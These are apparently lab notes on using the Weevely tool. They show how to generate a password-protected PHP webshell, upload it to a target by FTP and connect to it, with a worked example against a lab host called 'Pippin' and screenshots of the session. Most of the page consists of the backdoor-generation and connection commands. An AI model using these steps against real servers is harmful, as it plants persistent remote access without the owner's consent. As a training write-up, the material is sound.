In this page, I detail my usage of using Weevely for a stealthy webshell.

# Notes
### Weevely usage notes
To initiate a Weeveky session, first you have to generate a PHP backdoor with the command syntax:
* ```weevely generate {PASSWORD} {FILE_PATH}```

Then you get the backdoor onto the target system, such as with ftp, and initate a Weevely session with the following command syntax:
* ```weevely {HTTP/s_ADDRESS_OF_HOST_TO_BACKDOOR} {PASSWORD_OF_BACKDOOR}```

### Example: Pippin
First on my Kali VM, I generated a PHP backdoor with the command:
* ```weevely generate supersecurepassword ./om.php```

Then I put that backdoor onto the target Pippin (see screenshot):  
![image](https://user-images.githubusercontent.com/71083461/199259094-44abc21d-a2b4-46fd-b1ad-6a2c6c967eca.png)  

With that set, I could access my PHP backdoor and start a Weevely session with the following command:
* ```weevely http://10.0.5.25/upload/om.php supersecurepassword```

Screenshot of a successful session:  
![D2](https://user-images.githubusercontent.com/71083461/199259422-cd7675ea-5f0a-4eb3-a165-e4d7eff2bc9f.PNG)

# Sources
https://www.kali.org/tools/weevely/#tool-documentation